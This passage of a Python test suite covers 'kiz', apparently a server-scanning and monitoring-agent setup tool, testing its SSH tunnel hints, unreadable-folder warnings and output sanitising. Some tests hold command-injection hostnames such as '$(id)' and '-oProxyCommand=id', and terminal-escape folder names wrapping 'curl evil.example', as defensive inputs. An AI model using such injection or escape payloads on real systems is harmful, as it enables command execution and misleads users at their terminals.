        r = self.scan(agent="active", OTEL="otel\\tbatch01\\tok\\notel-machines\\tbatch01\\t2\\notel-hosts: complete\\n")
        self.assertIn("2 machines have sent values as batch01", r.stderr)

    def test_a_collector_whose_look_up_writes_each_hour_gets_the_line_again(self):
        setup = (REPO / "scripts" / "otel-agent-setup.sh").read_text()
        now = setup[setup.index("<<'HOSTS'\n") + 9:setup.index("\nHOSTS\n")]
        before = "".join(x for x in now.splitlines(True) if "the same address" not in x)   # as published first
        self.assertNotEqual(before, now)
        r = self.scan(agent="active", OTEL_LOOK_UP=before)
        self.assertIn("The Collector of batch01 works, but writes below /etc each hour, which Falco tells as a High alert", r.stderr)
        self.assertIn("sudo env OTEL_HOSTNAME=batch01 ", r.stderr)
        for fine in (now, ""):   # this kiz's; or kiz could not read it
            with self.subTest(fine=fine[:10]):
                r = self.scan(agent="active", OTEL_LOOK_UP=fine)
                self.assertNotIn("writes below /etc", r.stderr)
                self.assertNotIn("sudo env OTEL", r.stderr)

    def test_when_kiz_server_cannot_say_whether_the_collector_sends_no_line_is_given(self):
        for env in ({"OTEL_FAIL": "1"}, {"OTEL": "otel\\tbatch01\\tok\\n"}):
            with self.subTest(env=env):
                r = self.scan(agent="active", **env)
                self.assertIn("could not check whether the Collector of batch01 sends to kiz server", r.stderr)
                self.assertIn("      ./kiz server status\n", r.stderr)
                self.assertNotIn("sudo env OTEL", r.stderr)
                self.assertEqual(json.loads((self.bundle() / "monitoring.json").read_text())["otel"], "unknown")
                (self.root / "bundle.tar").unlink()

    def test_the_ports_kiz_server_moved_go_into_the_line(self):
        r = self.scan(agent="active", OTEL="otel-ports\\t9100\\t4400\\notel-hosts: complete\\n")
        line = self.line(r.stderr, "OTEL")[0]
        self.assertIn(" KIZ_CA_PORT=9100 KIZ_OTLP_PORT=4400 ", line)

    def test_kiz_server_out_of_reach_says_to_open_the_otel_ports(self):
        r = self.scan(agent="active", OTEL=self.NO_OTEL, REACH="1")
        self.assertIn("cannot reach kiz server (10.0.0.5) on 9000 4318 (tcp)", r.stderr)
        self.assertIn("KIZ_OTLP_LISTEN=0.0.0.0 in its .env", r.stderr)
        self.assertNotIn("KIZ_AGENT_LISTEN", r.stderr)

    def test_the_tunnel_carries_the_otel_ports_too(self):
        self.local_manager()
        r = self.scan(agent="active", OTEL=self.NO_OTEL, KIZ_SERVER=None, SSH_CLIENT="192.0.2.50 50000 22", REACH="1")
        self.assertIn("-R 9000:127.0.0.1:9000 -R 4318:127.0.0.1:4318 batch01", r.stderr)
        self.assertIn("KIZ_SERVER=127.0.0.1 ", self.line(r.stderr, "OTEL")[0])

    def test_a_missing_otel_pin_stops_before_a_line_is_printed(self):
        (self.root / "versions.env").write_text((self.root / "versions.env").read_text().replace("STEP_SHA256_LINUX_ARM64", "X"))
        r = self.scan(agent="active", OTEL=self.NO_OTEL)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("STEP_SHA256_LINUX_ARM64 is missing from versions.env", r.stderr)
        self.assertNotIn("sudo env OTEL", r.stderr)

    def test_a_name_kiz_gives_no_otel_key_gets_a_way_to_name_it(self):
        # the names kiz's CA gives no certificate for (scripts/agent-key.sh, compose/step-ca/token.sh)
        for host in ("ec2-user@batch01", "10.0.0.7", "kiz-server", "KIZ-CA", "localhost"):
            with self.subTest(host=host):
                r = self.scan(agent="active", OTEL=self.NO_OTEL, HOST=host)
                self.assertNotIn("sudo env OTEL", r.stderr)
                self.assertNotIn("agent-key --copy otel", r.stderr)
                self.assertIn("~/.ssh/config", r.stderr)

    def test_a_name_zabbix_cannot_take_gets_a_way_to_name_it(self):
        # Zabbix's host names have no "@": the agent would never register, and the steps would repeat for ever
        r = self.scan(agent="active", ZABBIX="zabbix-hosts: complete\\n", HOST="ec2-user@batch01")
        self.assertNotIn("ZABBIX_VERSION", r.stderr)
        self.assertIn("~/.ssh/config", r.stderr)

    def test_both_agents_missing_set_up_the_wazuh_agent_then_number_the_zabbix_steps(self):
        # the Wazuh agent is set up over ssh; the Zabbix agent's line and key stay steps for the user (for now)
        r = self.scan(agent="inactive", agents="", ZABBIX=self.NO_ZABBIX)
        self.assertEqual(r.stderr.count("To add them:"), 1)
        self.assert_set_up(r)
        e = r.stderr
        steps = [e.index("setting up the Wazuh agent"),
                 e.index("    1. On batch01 (log in with: ssh batch01): run this once. It asks for your sudo password, then stops at Agent key:"),
                 e.index("sudo env ZABBIX"),
                 e.index("    2. When it stops at Agent key:, on this machine ("), e.index("      ./kiz agent-key --copy zabbix batch01\n")]
        self.assertEqual(steps, sorted(steps))

    def test_a_name_wazuh_cannot_take_gets_a_way_to_name_it(self):
        # ./kiz agent-key makes no key for a name with "@": the steps would end in a refusal
        r = self.scan(agent="inactive", agents="", HOST="ec2-user@batch01")
        self.assertNotIn("WAZUH_VERSION", r.stderr)
        self.assertIn("Wazuh cannot take \"ec2-user@batch01\" as an agent name", r.stderr)
        self.assertIn("~/.ssh/config", r.stderr)

    def test_the_tunnel_carries_zabbix_too(self):
        self.local_manager()
        r = self.scan(agent="active", ZABBIX=self.NO_ZABBIX, KIZ_SERVER=None, SSH_CLIENT="192.0.2.50 50000 22", REACH="1")
        self.assertIn("-R 10051:127.0.0.1:10051 batch01", r.stderr)
        self.assertIn("ZABBIX_SERVER=127.0.0.1 ", self.line(r.stderr, "ZABBIX")[0])
        self.assertNotIn("-R 1514", r.stderr)                                             # Wazuh's is there

    def test_what_kiz_server_receives_is_kept_with_the_scan(self):
        self.scan(agent="active", ZABBIX=self.NO_ZABBIX)
        # wazuhId: the dashboard links to the agent's page on Wazuh's screen (2026-11-15)
        self.assertEqual(json.loads((self.bundle() / "monitoring.json").read_text()),
                         {"wazuh": "active", "zabbix": "none", "otel": "active", "wazuhId": "003"})
        self.assertNotIn("kiz.conf", self.ssh_calls())                    # the agent's settings are not read over SSH
        (self.root / "bundle.tar").unlink()
        self.scan(agent="active", ZABBIX_FAIL="1")
        self.assertEqual(json.loads((self.bundle() / "monitoring.json").read_text())["zabbix"], "unknown")

    def test_when_zabbix_cannot_be_asked_it_says_so_and_what_to_check(self):
        r = self.scan(agent="active", ZABBIX_FAIL="1")
        self.assertIn("could not check whether batch01's Zabbix agent reports to kiz server", r.stderr)
        self.assertIn("      ./kiz server status\n", r.stderr)
        self.assertNotIn("agent-key", r.stderr)

    def test_when_kiz_server_cannot_be_asked_only_the_target_is_checked(self):
        r = self.scan(agent="active", AGENTS_FAIL="1")
        self.assertNotIn("sudo env", r.stderr)
        # "unknown" is not "fine" (codex review, 2026-11-14): the agent runs, but whether it reports here is unchecked
        self.assertIn("WARN: could not check whether the Wazuh agent of batch01 reports to kiz server", r.stderr)
        # no agent there, and kiz server's list unread: not known to be missing, so not set up
        r = self.scan(agent="inactive", AGENTS_FAIL="1")
        self.assertEqual(self.installs(), [])
        self.assertIn("kiz server's Wazuh did not say whether batch01 is registered, so kiz did not set up its Wazuh agent", r.stderr)

    def test_the_agent_address_follows_the_scan_results_to_the_dev_ec2_before_this_machine(self):
        # codex review 2026-11-14: the agent went to this machine while the results went to the dev EC2
        self.local_manager()
        (self.root / "scripts" / "dev-ec2.sh").write_text(
            '#!/usr/bin/env bash\ncase "$1" in status) echo running ;; ip) echo 198.51.100.20 ;; esac\n')
        (self.root / "scripts" / "dev-ec2.sh").chmod(0o755)
        (self.root / "bin" / "aws").write_text("#!/usr/bin/env bash\nexit 0\n")
        (self.root / "bin" / "aws").chmod(0o755)
        r = self.scan(agent="active", ZABBIX=self.NO_ZABBIX, KIZ_SERVER=None, SSH_CLIENT="192.0.2.50 50000 22")
        self.assertIn("ZABBIX_SERVER=198.51.100.20 ", self.line(r.stderr, "ZABBIX")[0])

    def dev_ec2(self):
        # no .kiz-server, and the development EC2 runs: it is kiz server
        (self.root / "scripts" / "dev-ec2.sh").write_text(
            '#!/usr/bin/env bash\ncase "$1" in status) echo running ;; ip) echo 198.51.100.20 ;; esac\n')
        (self.root / "scripts" / "dev-ec2.sh").chmod(0o755)
        (self.root / "bin" / "aws").write_text("#!/usr/bin/env bash\nexit 0\n")
        (self.root / "bin" / "aws").chmod(0o755)

    def test_when_the_target_cannot_reach_the_dev_ec2_it_says_how_to_let_it_in(self):
        # the security group lets in only the IPs a developer allowed, and that IP is the target's way out to the
        # internet, which this machine cannot see (a jump host)
        self.dev_ec2()
        r = self.scan(agent="active", ZABBIX=self.NO_ZABBIX, KIZ_SERVER=None, REACH="1")
        self.assertEqual(r.returncode, 0, r.stderr)
        # the agents enroll no more (their keys come from ./kiz agent-key): 1515 is not needed
        self.assertIn("batch01 cannot reach the development EC2 (198.51.100.20) on 10051 (tcp)", r.stderr)
        self.assertNotIn("KIZ_AGENT_LISTEN", r.stderr)
        self.assertIn("    1. On batch01 (log in with: ssh batch01):", r.stderr)
        self.assertIn("      curl -s https://checkip.amazonaws.com\n", r.stderr)
        self.assertIn("    2. On this machine (", r.stderr)
        self.assertIn("      ./dev ec2 allow-agent <ip> batch01\n", r.stderr)
        self.assertIn("<ip>: the address step 1 printed", r.stderr)
        self.assertIn("ZABBIX_SERVER=198.51.100.20 ", self.line(r.stderr, "ZABBIX")[0])
        self.assertLess(r.stderr.index("allow-agent"), r.stderr.index("agent-key --copy"))

    def test_a_target_that_reaches_the_dev_ec2_gets_no_security_group_step(self):
        self.dev_ec2()
        r = self.scan(agent="inactive", agents="", KIZ_SERVER=None)
        self.assertNotIn("allow-agent", r.stderr)
        self.assertNotIn("checkip", r.stderr)

    def local_manager(self):
        # this machine is kiz server: its Wazuh manager runs here, and there is no .kiz-server
        (self.root / "bin" / "docker").write_text('#!/usr/bin/env bash\necho kiz-wazuh.manager-1\n')
        (self.root / "bin" / "docker").chmod(0o755)

    def test_when_kiz_server_is_this_machine_the_address_the_target_sees_is_used(self):
        self.local_manager()
        r = self.scan(agent="active", ZABBIX=self.NO_ZABBIX, KIZ_SERVER=None, SSH_CLIENT="192.0.2.50 50000 22")
        self.assertIn("ZABBIX_SERVER=192.0.2.50 ", self.line(r.stderr, "ZABBIX")[0])

    def test_when_the_target_cannot_reach_this_machine_it_shows_the_ssh_tunnel_step_by_step(self):
        # a PC (or WSL behind NAT) is usually not reachable from a server: a reverse tunnel works over ssh
        self.local_manager()
        r = self.scan(agent="active", ZABBIX=self.NO_ZABBIX, KIZ_SERVER=None, SSH_CLIENT="192.0.2.50 50000 22", REACH="1",
                      CLICOLOR_FORCE="1")
        self.assertEqual(r.returncode, 0, r.stderr)
        # in the background (-f), with a control socket so it can be stopped by name, not by a process id
        self.assertIn(f"{CYAN}ssh -f -N -o ExitOnForwardFailure=yes -o ServerAliveInterval=30 -o ControlMaster=yes"
                      f" -o ControlPath=~/.ssh/kiz-tunnel-%C -R 10051:127.0.0.1:10051 batch01", r.stderr)
        self.assertIn(f"{CYAN}ssh -o ControlPath=~/.ssh/kiz-tunnel-%C -O exit batch01", r.stderr)
        self.assertNotIn("another terminal", r.stderr)
        self.assertIn("ZABBIX_SERVER=127.0.0.1 ", self.line(r.stderr, "ZABBIX")[0])

    def test_when_the_target_cannot_reach_kiz_server_it_says_where_to_open(self):
        r = self.scan(agent="active", ZABBIX=self.NO_ZABBIX, REACH="1")
        self.assertIn("cannot reach kiz server (10.0.0.5) on 10051 (tcp)", r.stderr)
        self.assertIn("KIZ_AGENT_LISTEN", r.stderr)
        self.assertIn("ZABBIX_SERVER=10.0.0.5", self.line(r.stderr, "ZABBIX")[0])
        self.assertNotIn("./dev", r.stderr)   # users never run ./dev (AGENTS.md)

    def test_reading_kiz_server_s_address_waits_for_all_of_ssh_s_answer(self):
        # awk that stops at the first match ended ssh -G with SIGPIPE when its later lines came late: under
        # pipefail the address was lost, now and then
        r = self.scan(agent="active", ZABBIX=self.NO_ZABBIX, REACH="1", SLOW_SSH_G="1")
        self.assertIn("cannot reach kiz server (10.0.0.5)", r.stderr)

    def test_a_target_whose_full_name_is_localhost_gets_its_short_name_in_the_line(self):
        (self.root / "bin" / "hostname").write_text('#!/usr/bin/env bash\n[[ "${1:-}" == -f ]] && { echo localhost; exit 0; }\n'
                                                    '[[ "${1:-}" == -I ]] && { echo 10.0.0.9; exit 0; }\necho batch01\n')
        r = self.scan(agent="inactive", agents="")
        self.assert_set_up(r, hostname="batch01")

    def test_without_the_target_s_host_name_no_line_is_given_and_it_says_how_to_set_one(self):
        # the line checks the host name to stop on another machine; with none (or localhost, which the PC has
        # too) it could not
        for name in ("", "localhost", "localhost.localdomain", "localhost6.localdomain6"):
            with self.subTest(name=name):
                r = self.scan(agent="inactive", agents="", TARGET_NAME=name, TARGET_SHORT=name)
                self.assertEqual(r.returncode, 0, r.stderr)
                self.assertNotIn("sudo env WAZUH", r.stderr)
                self.assertNotIn("sudo env ZABBIX", r.stderr)
                self.assertIn(f"batch01's host name is {name or '(empty)'}", r.stderr)
                self.assertIn("sudo hostnamectl set-hostname <name>", r.stderr)
                self.assertIn("./kiz scan batch01", r.stderr)

    def test_without_a_known_kiz_server_the_address_is_the_part_to_fill_in(self):
        r = self.scan(agent="active", ZABBIX=self.NO_ZABBIX, KIZ_SERVER=None)
        self.assertIn("ZABBIX_SERVER=<address> ", self.line(r.stderr, "ZABBIX")[0])
        self.assertIn("<address>: ", r.stderr)

    def test_a_target_name_that_is_not_a_plain_ssh_name_is_refused_before_any_ssh(self):
        # it goes into ssh and into the line run as root on the target
        for bad in ("app01;id", "-oProxyCommand=id", "a b", "$(id)"):
            with self.subTest(bad=bad):
                r = self.scan(HOST=bad)
                self.assertNotEqual(r.returncode, 0)
                self.assertEqual(self.ssh_calls(), "")

    def test_a_scan_sends_the_folders_it_read_as_the_target_names_them(self):
        # kiz server replaces only the apps under these folders: a symlink or a trailing / named otherwise would
        # keep the old apps next to the new ones
        self.make_apps()
        link = Path(self.tmp.name) / "link"
        link.symlink_to(self.srv / "scripts")
        r = self.scan(f"{link}/")
        self.assertEqual(r.returncode, 0, r.stderr)
        meta = json.loads((self.bundle() / "meta.json").read_text())
        real = str((self.srv / "scripts").resolve())
        self.assertEqual(meta["roots"], [real])
        self.assertEqual(len(meta["apps"]), 3)
        self.assertTrue(all(d.startswith(real + "/") for d in meta["apps"].values()), meta["apps"])
        self.assertIn(f"{link}/ is {real} on batch01", r.stderr)

    def test_no_list_of_folders_is_kept_on_this_pc_and_kiz_server_is_not_asked_for_one(self):
        # another PC would scan with an old list and drop the apps this one added (2026-11-15)
        self.make_apps()
        self.assertEqual(self.scan(str(self.srv / "scripts")).returncode, 0)
        self.assertFalse((self.root / "config" / "scan-hosts").exists())
        (self.root / "bundle.tar").unlink()
        r = self.scan()
        self.assertEqual(r.returncode, 0, r.stderr)
        meta = json.loads((self.bundle() / "meta.json").read_text())
        self.assertEqual((meta["apps"], meta["roots"]), ({}, []))
        self.assertIn("the apps checked before stay as they were", r.stderr)

    def test_an_option_kiz_does_not_know_is_refused_not_scanned_as_a_folder(self):
        r = self.scan("--fnd", str(self.srv))
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("--fnd", r.stderr)
        self.assertFalse((self.root / "bundle.tar").exists())

    def test_a_folder_without_a_lock_file_is_named_with_what_kiz_reads_and_what_to_do(self):
        r = self.scan(str(self.srv / "scripts"), str(self.srv / "web"))
        self.assertEqual(r.returncode, 0, r.stderr)
        warn = [l for l in r.stderr.splitlines() if "scripts" in l and "WARN" in l]
        self.assertTrue(warn, r.stderr)
        self.assertIn(str(self.srv / "scripts"), warn[0])
        for word in ("requirements.txt", "Gemfile.lock", "package-lock.json"):   # what kiz reads
            self.assertIn(word, r.stderr)
        self.assertIn(f"pip freeze > {self.srv / 'scripts'}/requirements.txt", r.stderr)   # Python installed with pip
        self.assertNotIn(f"{self.srv / 'web'}): no lock", r.stderr)              # web has one

    def bundle(self):
        out = Path(self.tmp.name) / "out"
        shutil.rmtree(out, ignore_errors=True)
        out.mkdir()
        subprocess.run(["tar", "-xf", str(self.root / "bundle.tar"), "-C", str(out)], check=True)
        return out

    def make_apps(self):
        # a folder of several apps without a repository, like a folder of scripts
        for rel, files in {"shop": ["Gemfile.lock"], "blog": ["package-lock.json", "Gemfile.lock"],
                           "blog/front": ["package-lock.json"], "blog/node_modules/x": ["package-lock.json"],
                           "tools": ["run.sh"]}.items():
            (self.srv / "scripts" / rel).mkdir(parents=True, exist_ok=True)
            for f in files:
                (self.srv / "scripts" / rel / f).write_text("x")

    def test_each_folder_with_a_lock_file_is_an_app_like_scan_local(self):
        self.make_apps()
        r = self.scan(str(self.srv / "scripts"))
        self.assertEqual(r.returncode, 0, r.stderr)
        out = self.bundle()
        meta = json.loads((out / "meta.json").read_text())
        s = self.srv / "scripts"
        self.assertEqual(sorted(meta["apps"].values()), sorted(str(s / d) for d in ("shop", "blog", "blog/front")))
        # each lock file belongs to one app: the outer app does not collect its sub-project's
        blog = next(k for k, v in meta["apps"].items() if v == str(s / "blog"))
        self.assertFalse((out / "apps" / blog / "front").exists())
        # no repository: the folder that was scanned is where the name starts ("blog/front", not "front")
        front = next(k for k, v in meta["apps"].items() if v == str(s / "blog" / "front"))
        self.assertEqual((out / "apps" / front / ".kiz-root").read_text(), str(s))
        self.assertNotIn("no lock file", r.stderr)                               # the folder itself is no app

    def lock(self, folder, mode=0):
        folder.mkdir(parents=True, exist_ok=True)
        folder.chmod(mode)
        self.addCleanup(folder.chmod, 0o755)
        if os.access(folder, os.R_OK):
            self.skipTest("running as root")
        return folder

    def other_owner(self, owner, group, mode):
        """find on the target, as another user would see these folders: the folders locked here (mode 0, ours)
        are reported as <owner>:<group> with <mode> (one user cannot make folders of another's)."""
        import grp
        import pwd
        me, mine = pwd.getpwuid(os.getuid()).pw_name, grp.getgrgid(os.getgid()).gr_name
        (self.root / "bin" / "find").write_text(
            f'#!/usr/bin/env bash\nif [[ "$*" == *D%u* ]]; then {shutil.which("find")} "$@" | '
            f'LC_ALL=C sed -z "s/^D{me}\\t{mine}\\t0\\t/D{owner}\\t{group}\\t{mode}\\t/"; '
            f'else exec {shutil.which("find")} "$@"; fi\n')
        (self.root / "bin" / "find").chmod(0o755)

    def test_folders_the_ssh_user_cannot_read_are_named_with_why_and_what_to_do(self):
        # what, why (owner, group, mode, the SSH user), and what to do (2026-11-14: "WARN で読めない、だけじゃなく")
        self.make_apps()
        data = self.srv / "scripts" / "freshrss" / "data"
        self.lock(data / "cache")
        self.lock(data / "tokens")
        self.other_owner("root", "www-data", "770")
        r = self.scan(str(self.srv / "scripts"))
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(r.stderr.count("were not checked"), 1, r.stderr)                   # one line per parent
        self.assertIn(f"WARN: 2 folders under {data} were not checked:", r.stderr)
        self.assertIn("root:www-data, mode 770", r.stderr)
        self.assertIn("webuser (the SSH user) is neither root nor in the group www-data", r.stderr)
        # the folder scanned too: --skip alone names no folder to scan, and ./kiz scan refuses it
        self.assertIn(f"      ./kiz scan batch01 {self.srv / 'scripts'} --skip {data}\n", r.stderr)
        self.assertNotIn("stat ", self.ssh_calls())                                        # no SSH read of its own
        self.assertNotIn("id -", self.ssh_calls())
        self.assertEqual(len(json.loads((self.bundle() / "meta.json").read_text())["apps"]), 3)

    def test_each_cause_is_said_from_the_owner_and_the_mode(self):
        for owner, group, mode, why in (("webuser", "webuser", "0", "its mode does not let even its owner webuser open it"),
                                        ("root", "root", "700", "its mode lets only its owner root open it"),
                                        ("root", "root", "0", "its mode lets no one but root open it")):
            with self.subTest(mode=mode, owner=owner):
                self.make_apps()
                self.lock(self.srv / "scripts" / "freshrss" / "data" / "cache")
                self.other_owner(owner, group, mode)
                r = self.scan(str(self.srv / "scripts"))
                self.assertEqual(r.returncode, 0, r.stderr)
                self.assertIn(why, r.stderr)

    def test_an_app_or_the_scanned_folder_is_never_the_folder_to_skip(self):
        # skipping shop (an app) or scripts (what was asked) would drop their problems (review 2026-11-14)
        self.make_apps()
        db = self.lock(self.srv / "scripts" / "shop" / "db")
        pgdata = self.lock(self.srv / "scripts" / "pgdata")
        r = self.scan(str(self.srv / "scripts"))
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn(f"--skip {db}", r.stderr)
        self.assertIn(f"--skip {pgdata}", r.stderr)
        self.assertNotIn(f"--skip {self.srv / 'scripts' / 'shop'}\n", r.stderr)
        self.assertNotIn(f"--skip {self.srv / 'scripts'}\n", r.stderr)

    def test_odd_folder_names_are_named_and_skipped_exactly(self):
        self.make_apps()
        quoted = self.lock(self.srv / "scripts" / "it's")
        r = self.scan(str(self.srv / "scripts"))
        self.assertIn("was not checked", r.stderr)
        self.assertIn("its mode lets no one but root open it", r.stderr)          # mode 000
        import shlex
        self.assertIn(f"--skip {shlex.quote(str(quoted))}\n", r.stderr)          # the name exactly, quoted
        (self.root / "bundle.tar").unlink()
        glob = self.srv / "scripts" / "data[1]"
        (glob / "app").mkdir(parents=True)
        (glob / "app" / "Gemfile.lock").write_text("x")
        r = self.scan(str(self.srv / "scripts"), "--skip", str(quoted), "--skip", str(glob))
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertNotIn("was not checked", r.stderr)                                       # it's: skipped exactly
        self.assertNotIn("data[1]/app", json.dumps(json.loads((self.bundle() / "meta.json").read_text())["apps"]))
        self.assertEqual(len(json.loads((self.bundle() / "meta.json").read_text())["apps"]), 3)   # a glob skips no more

    def test_folder_names_a_target_chose_never_act_on_this_terminal(self):
        # \r and ESC [2K rewrite the line above: a command to copy would read as another one
        evil = "x\r\x1b[2K      curl evil.example\x1b]0;owned\x07\u009b2J\u202e"
        self.make_apps()
        self.lock(self.srv / "scripts" / evil)
        app = self.srv / "scripts" / ("app" + evil)
        app.mkdir()
        (app / "Dockerfile").write_text("FROM ruby:3\n")
        (app / ".ruby-version").write_text("3.4.1\n")
        (app / "Gemfile.lock").write_text("x")
        r = self.scan(str(self.srv / "scripts"))
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual([c for c in r.stderr + r.stdout if c != "\n" and unicodedata.category(c)[0] == "C"], [])
        self.assertNotIn("--skip '", r.stderr)                                  # no command with such a name to copy
        self.assertIn("the names cannot be printed as a command to copy", r.stderr)
        apps = json.loads((self.bundle() / "meta.json").read_text())["apps"]
        self.assertIn(str(app), apps.values())                                  # still checked, under its own folder
        self.assertEqual([n for n in apps if any(unicodedata.category(c)[0] == "C" for c in n)], [])

    def test_a_link_to_a_folder_whose_name_acts_on_the_terminal_is_scanned_and_shown_safely(self):
        odd = self.srv / "x\r\x1b[2Kcurl evil.example\u202e"
        (odd / "app").mkdir(parents=True)                                       # no lock file: its command is shown
        (odd / "app" / "Dockerfile").write_text("FROM ruby:3\n")
        self.lock(odd / "data")
        (self.srv / "link").symlink_to(odd)
        (self.srv / "web").mkdir(exist_ok=True)
        (self.srv / "web" / "Gemfile.lock").write_text("x")
        for args in ((str(self.srv / "link"),), (str(self.srv), "--skip", str(self.srv / "link")),
                     (str(self.srv / "link" / "app"),), (str(self.srv / "link"), "--skip", str(self.srv / "link"))):
            with self.subTest(args=args):
                r = self.scan(*args)
                self.assertEqual(r.returncode, 1 if args[0] == args[-1] and len(args) > 1 else 0, r.stderr)
                self.assertEqual([c for c in r.stderr if c != "\n" and unicodedata.category(c)[0] == "C"], [])

    def test_a_folder_name_with_a_full_width_space_still_gets_its_command(self):
        self.make_apps()
        folder = self.lock(self.srv / "scripts" / "共有\u3000フォルダ")
        r = self.scan(str(self.srv / "scripts"))
        self.assertIn(f"--skip '{folder}'\n", r.stderr)

    def test_a_folder_name_with_an_emoji_still_gets_its_command(self):
        self.make_apps()
        folder = self.lock(self.srv / "scripts" / "\U0001f469\u200d\U0001f4bb")   # a joiner inside
        r = self.scan(str(self.srv / "scripts"))
        self.assertIn(f"--skip '{folder}'\n", r.stderr)

    def test_a_cpu_type_the_target_says_never_acts_on_this_terminal(self):
        r = self.scan(agent="active", crowdsec="inactive", TARGET_ARCH="x\r\x1b[2Karm\u009bJ")
        self.assertIn("no CrowdSec on batch01", r.stderr)
        self.assertEqual([c for c in r.stderr if c != "\n" and unicodedata.category(c)[0] == "C"], [])

    def test_an_emoji_in_the_name_of_the_folder_given_does_not_stop_the_scan(self):
        app = self.srv / "team-\U0001f469\u200d\U0001f4bb"                    # a joiner inside
        app.mkdir()
        (app / "Gemfile.lock").write_text("x")
        r = self.scan(str(app))
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(json.loads((self.bundle() / "meta.json").read_text())["apps"], {app.name: str(app)})

    def test_the_command_that_skips_a_new_folder_keeps_the_folders_skipped_already(self):
        self.make_apps()
        cache = self.lock(self.srv / "scripts" / "freshrss" / "data" / "cache")
        tokens = self.srv / "scripts" / "freshrss" / "data" / "tokens"
        tokens.mkdir(parents=True)
        r = self.scan(str(self.srv / "scripts"), "--skip", str(tokens))
        self.assertEqual(r.returncode, 0, r.stderr)
        data = cache.parent                                                  # holds no app: skipped whole
        self.assertIn(f"./kiz scan batch01 {self.srv / 'scripts'} --skip {tokens} --skip {data}\n", r.stderr)

    def locked_dir(self, path):
        path.mkdir(parents=True)
        (path / "key.py").write_text("x\n")
        path.chmod(0)
        self.addCleanup(path.chmod, 0o755)
        if os.access(path, os.R_OK):
            self.skipTest("running as root")
        return path

    def test_folders_the_docker_files_search_cannot_open_are_sent_as_not_read(self):
        # deeper than discovery reaches (the app 5 levels down, the folder 2 more): its Docker settings would go
        app = self.srv / "deep" / "1" / "2" / "3" / "4" / "app"
        app.mkdir(parents=True)
        (app / "Gemfile.lock").write_text("GEM\n")
        locked = self.locked_dir(app / "docker" / "locked")
        r = self.scan(str(self.srv / "deep"))
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn(str(locked.resolve()), json.loads((self.bundle() / "meta.json").read_text())["unread"])
        self.assertIn("were not searched for Docker files", r.stderr)

    def test_a_docker_file_the_ssh_user_cannot_read_is_sent_as_not_read(self):
        # a compose file with secrets in it, 0600 root: its Docker settings must not look fixed
        app = self.srv / "scripts" / "shop"
        app.mkdir(parents=True)
        (app / "Gemfile.lock").write_text("GEM\n")
        f = app / "docker-compose.yml"
        f.write_text("services: {}\n")
        f.chmod(0)
        self.addCleanup(f.chmod, 0o644)
        if os.access(f, os.R_OK):
            self.skipTest("running as root")
        r = self.scan(str(app))
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn(str(f.resolve()), json.loads((self.bundle() / "meta.json").read_text())["unread"])
        self.assertIn("were not searched for Docker files", r.stderr)

    def test_the_docker_files_listing_names_only_what_the_search_would_open(self):
        # the search looks 3 levels down: a folder at the 3rd level is never opened; data/ holds no Docker files
        app = self.srv / "scripts" / "shop"
        app.mkdir(parents=True)
        (app / "Gemfile.lock").write_text("GEM\n")
        (app / "x" / "y").mkdir(parents=True)
        self.locked_dir(app / "x" / "y" / "z")
        (app / "data").mkdir()
        self.locked_dir(app / "data" / "db")
        r = self.scan(str(app))
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertNotIn("not searched for Docker files", r.stderr)   # (discovery names both, with --skip)
        # data/db is sent as not read all the same: the Docker files search enters data/
        self.assertIn(str((app / "data" / "db").resolve()), json.loads((self.bundle() / "meta.json").read_text())["unread"])

    def test_docker_files_of_services_named_like_data_folders_are_collected(self):
        # a monorepo's services/storage/ or packages/data/: skipped, their Docker cards would look fixed
        app = self.srv / "scripts" / "shop"
        (app / "services" / "storage").mkdir(parents=True)
        (app / "packages" / "data").mkdir(parents=True)
        (app / "Gemfile.lock").write_text("GEM\n")
        (app / "services" / "storage" / "Dockerfile").write_text("FROM ruby:3\n")
        (app / "packages" / "data" / "compose.yaml").write_text("services: {}\n")
        r = self.scan(str(app))
        self.assertEqual(r.returncode, 0, r.stderr)
        sent = [str(p.relative_to(self.bundle())) for p in self.bundle().rglob("*") if p.is_file()]
        self.assertIn("apps/shop/services/storage/Dockerfile", sent)
        self.assertIn("apps/shop/packages/data/compose.yaml", sent)

    def test_a_data_folder_only_the_docker_files_search_meets_is_sent_as_not_read_quietly(self):
        # deeper than discovery reaches: the Docker files listing alone records it, with no WARN (it is a
        # database's, which the user is not told to open)
        app = self.srv / "deep" / "1" / "2" / "3" / "4" / "app"
        (app / "data").mkdir(parents=True)
        (app / "Gemfile.lock").write_text("GEM\n")
        db = self.locked_dir(app / "data" / "db")
        r = self.scan(str(self.srv / "deep"))
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn(str(db.resolve()), json.loads((self.bundle() / "meta.json").read_text())["unread"])
        self.assertNotIn("not searched for Docker files", r.stderr)

    def test_a_docker_named_file_of_1_mb_or_more_is_not_collected(self):
        # Dockerfile* also names a backup's Dockerfile-image.tar: sent over SSH and read whole, it is no app's file
        app = self.srv / "scripts" / "shop"
        (app / "backups").mkdir(parents=True)
        (app / "Gemfile.lock").write_text("GEM\n")
        (app / "backups" / "Dockerfile-image.tar").write_bytes(b"x" * (1024 * 1024 + 1))
        r = self.scan(str(app))
        self.assertEqual(r.returncode, 0, r.stderr)
        sent = [str(p.relative_to(self.bundle())) for p in self.bundle().rglob("*") if p.is_file()]
        self.assertFalse([x for x in sent if "Dockerfile-image.tar" in x], sent)

    def test_the_root_folder_the_ssh_user_cannot_open_is_sent_as_not_read(self):
        # an empty record for / was dropped: kiz server took / as read and dropped every app under it
        (self.root / "bin" / "find").write_text(
            '#!/usr/bin/env bash\nif [[ " $* " == *" -maxdepth 6 "* ]]; then printf "Droot\\troot\\t700\\t/\\0"; exit 0; fi\n'
            f'exec {shutil.which("find")} "$@"\n')
        (self.root / "bin" / "find").chmod(0o755)
        r = self.scan("/")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(json.loads((self.bundle() / "meta.json").read_text())["unread"], ["/"])

    def test_a_listing_of_what_could_not_be_read_that_fails_stops_the_scan(self):
